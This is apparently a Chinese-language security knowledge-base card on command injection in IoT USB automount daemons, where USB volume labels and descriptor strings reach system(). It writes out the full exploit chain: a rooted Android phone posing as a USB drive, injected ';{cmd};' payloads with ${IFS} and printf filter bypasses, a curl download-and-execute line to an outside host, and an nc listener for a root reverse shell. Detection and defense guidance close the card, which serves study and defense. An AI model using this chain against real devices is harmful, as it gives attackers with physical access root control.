---
id: iot-hardware-usb-mass-storage-attribute-command-injection
title: IoT 设备自动挂载 USB 大容量存储的属性命令注入：磁盘标签/iManufacturer/iProduct 拼入 system()，$IFS 绕过空格斜杠过滤以 root 执行
type: scenario
domain: iot
path: iot/hardware
technique: usb-mass-storage-attribute-command-injection
tags:
- iot
- usb
- mass-storage
- command-injection
- system
- physical-access
- android
- ifs
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1273
  verified_at: '2026-12-14T21:06:24+08:00'
  notes: 已对照原文全文核对：漏洞代码片段 snprintf(dir,"/mnt/storage/%s%s%s",LABEL,iManufacturer,iProduct)+system(cmd)、删除空格与斜杠后用 ${IFS}/printf\x2f 绕过、Android 8.1 Nexus 5X sysfs /sys/class/android_usb/android0 切换 mass_storage、7 轮写入 /a 后 sh 执行、nc 收到 uid=0(root) 回显，均与原文一致；dedup 与车机 LABEL 路径穿越卡对比为不同 sink（system shell 注入 vs 挂载路径穿越），非同一链；内部链接均存在；原文未点名受影响设备/版本，未设 affected_versions；PoC 未复跑
url: /docs/iot/hardware/iot-hardware-usb-mass-storage-attribute-command-injection/
draft: false
kb_aliases:
- 恶意 USB 大容量存储
- USB 设备属性命令注入
- iProduct 命令注入
- iManufacturer 命令注入
- 磁盘标签命令注入
- Android 模拟 USB 大容量存储
- automount 命令注入
- $IFS 绕过空格过滤
---

## 一句话结论

当 IoT 设备插入 USB 大容量存储后自动挂载，并把 USB 设备自报的磁盘标签（LABEL）、iManufacturer、iProduct 字符串拼进挂载目录名再交给 `system()` 执行时，攻击者可用已 root 的 Android 手机伪造恶意 USB 大容量存储设备，在这些属性里注入 shell 命令（用 `${IFS}` 表示空格、用 `printf '\x2f'` 生成 `/`，绕过删除空格与斜杠的过滤），以 root 身份执行任意命令并反弹 shell。

## 原理

- **攻击面是自动挂载对 USB 元数据的信任**：U 盘文件系统的卷标、USB 描述符中的厂商字符串 `iManufacturer`、产品字符串 `iProduct` 都由攻击者在制作设备时任意设定，属于外部可控输入；不少 IoT 设备把“插入 USB 自动挂载”当作可信动作，直接用这些属性生成挂载目录。
- **漏洞代码模式**（原文 PoC 摘要）：
  ```c
  snprintf(dir, DIR_SIZE, "/mnt/storage/%s%s%s", LABEL, iManufacturer, iProduct);
  snprintf(cmd, CMD_SIZE, "mount %s %s", /dev/DEVICE, dir);
  system(cmd);
  ```
  `system()` 通过 `/bin/sh -c` 执行，属性中的 `;`、`{}`、`$()`、反引号等 shell 元字符会被解释；拼接结果一旦包含注入内容，就能在 `mount` 命令之后执行任意命令。
- **为什么过滤空格和 `/` 仍能利用**：守护进程会从属性中删除空格与斜杠，但 shell 在展开阶段仍把 `${IFS}` 当作空白；斜杠可用 `printf '\x2f'` 生成并存入变量，再拼接出路径。注入形态为 `;{cmd};`——分号结束原命令，花括号把注入命令组成一组交给 shell。
- **攻击者侧如何造恶意 USB 设备**：文章用一台已 root 的 Nexus 5X（Android 8.1）把手机变成自定义 USB 大容量存储。该机的 ConfigFS `mass_storage` 函数不可用（`Function not implemented`），改走旧版 sysfs `/sys/class/android_usb/android0`：`enable=0` → `functions=mass_storage` → `f_mass_storage/lun/file=<backing.img>` → `enable=1`；`iManufacturer`/`iProduct`/`idProduct` 也可在 `enable=0` 时直接写入。backing.img 用 `dd` + `fdisk`（DOS 分区表 + FAT32 分区）+ `losetup --offset 1048576` + `mkdosfs -n "<卷标>"` 制作，卷标即攻击者可控的 LABEL。
- **为什么危害是 root**：挂载守护进程以 root 运行，`system()` 继承其权限，注入命令直接以 root 执行；文章最终以 `nc` 收到 `uid=0(root)` 的反弹 shell。
- **根因**：外部物理设备提供的元数据未经校验进入 shell 命令，黑名单式删除少量字符不构成安全边界。

## 触发条件

- IoT 设备在 USB 大容量存储插入后自动挂载，挂载目录名/命令中拼接了卷标、`iManufacturer`、`iProduct` 等设备属性。
- 拼接结果交给 `system()`/`popen()` 等经 shell 执行的函数（而非 `execve` 参数数组）。
- 过滤仅删除空格、`/` 等少量字符，`${IFS}`、`;`、`{}`、`$()` 等仍可用。
- 攻击者能物理接触目标 USB 口，并有一台可模拟 USB 大容量存储的设备（root Android、Raspberry Pi Zero、USB Armory 等）。

## 利用步骤

1. 制作后端镜像并控制卷标（在 root Android 上）：
   ```text
   dd if=/dev/zero of=backing.img count=50 bs=1M
   echo -e -n 'o\nn\n\n\n\n\nt\nc\nw\n' | fdisk backing.img
   losetup --offset 1048576 -f backing.img /dev/loop0
   mkdosfs -n "HAX" /dev/loop0
   losetup -d /dev/loop0
   ```
2. 把手机切换为 USB 大容量存储（先 `adb tcpip 5555` 改走网络，避免 USB 断开后失联）：
   ```text
   echo 0 > /sys/class/android_usb/android0/enable
   echo '/data/local/tmp/backing.img' > /sys/class/android_usb/android0/f_mass_storage/lun/file
   echo 'mass_storage' > /sys/class/android_usb/android0/functions
   echo 1 > /sys/class/android_usb/android0/enable
   ```
3. 在 `enable=0` 时把 payload 写入 `iProduct`（或 `iManufacturer`/卷标），再 `enable=1` 触发目标重新挂载：
   ```text
   echo 0 > enable
   echo ';{cmd};' > iProduct
   echo 1 > enable
   ```
4. 由于空格与 `/` 被删除，payload 用 `${IFS}` 表示空格、`printf$IFS'\x2f'` 生成 `/`；受属性长度/单次执行限制，分多轮把下载并执行脚本的命令逐行写进 `/a`，最后执行 `sh${IFS}a`。文章的分步内容最终等价于：
   ```text
   b=/
   s=" "
   u=http:$b${b}192.168.1.152:8000${b}shell
   curl$s-s$s-o${s}shell$s$u
   chmod$s+x${s}shell
   ${b}shell
   ```
5. 攻击机 `nc -l -p 3567` 监听，插入设备后收到 root shell（文章回显 `uid=0(root)`）。

## PoC

漏洞侧代码模式（原文给出的最小片段）：

```c
snprintf(dir, DIR_SIZE, "/mnt/storage/%s%s%s", LABEL, iManufacturer, iProduct);
snprintf(cmd, CMD_SIZE, "mount %s %s", /dev/DEVICE, dir);
system(cmd);
```

攻击侧注入入口（Android sysfs）：

```text
echo 0 > /sys/class/android_usb/android0/enable
echo ';{cmd};' > /sys/class/android_usb/android0/iProduct
echo 1 > /sys/class/android_usb/android0/enable
```

说明：文章完整链使用 7 轮属性写入把脚本逐行落到 `/a`，再 `sh${IFS}a` 执行；`${IFS}` 与 `printf \x2f` 用于绕过“删除空格与斜杠”的过滤。目标设备型号原文未点名。

## 变体与关联

- 关联 [[iot-vehicle-usb-label-mount-path-traversal-logger-shell]]：同一“恶意 U 盘 + automount”攻击面，但那条链是卷标 `../../usr/bin` 的挂载路径穿越覆盖系统命令，本卡是设备属性进入 `system()` 的 shell 命令注入，sink 与绕过方式不同。
- 变体：只过滤空格时还可用 `$'\x20'`、Tab、`<`/重定向等替代空白；过滤斜杠时可用 `printf`、变量切片（`${PATH:0:1}`）、`${PWD:0:1}` 等生成 `/`。
- 变体：攻击侧设备可换成 Raspberry Pi Zero、USB Armory 或任意支持 USB gadget/ConfigFS mass_storage 的 Linux；ConfigFS 可用时走 `/config/usb_gadget/g1/functions/mass_storage.0`。
- 关联：BadUSB HID 注入是物理 USB 初始访问的另一形态（[[pentest-initial-access-digispark-badusb-powershell-alias-caret-concat-evasion]]、[[pentest-initial-access-rp2040-circuitpython-badusb-payload-script]]）。
- 边界：设备用固定挂载点/`mount -L`、对属性做字符白名单或哈希、或以 `execve` 参数数组调用 mount（不经 shell）时不可利用。

## 检测与防御

- 检测：挂载守护进程代码中出现 `system`/`popen` 拼接 `LABEL`、`iManufacturer`、`iProduct`；挂载命令/进程参数中出现 `${IFS}`、`;{`、`$(` 等 shell 元字符；挂载目录名含元字符；设备出现异常外向 shell 连接。
- 防御：不信任 USB 设备自报属性；需要唯一目录名时用 UUID 或对属性做 SHA256 等哈希，并做严格字符白名单；用 `execve` 参数数组替代 `system()`；自动挂载默认关闭或需用户确认；挂载加 `nosuid,nodev,noexec`。
- 根因：外部物理设备元数据进入 shell 命令，长度/字符黑名单无法替代输入校验与安全 API。
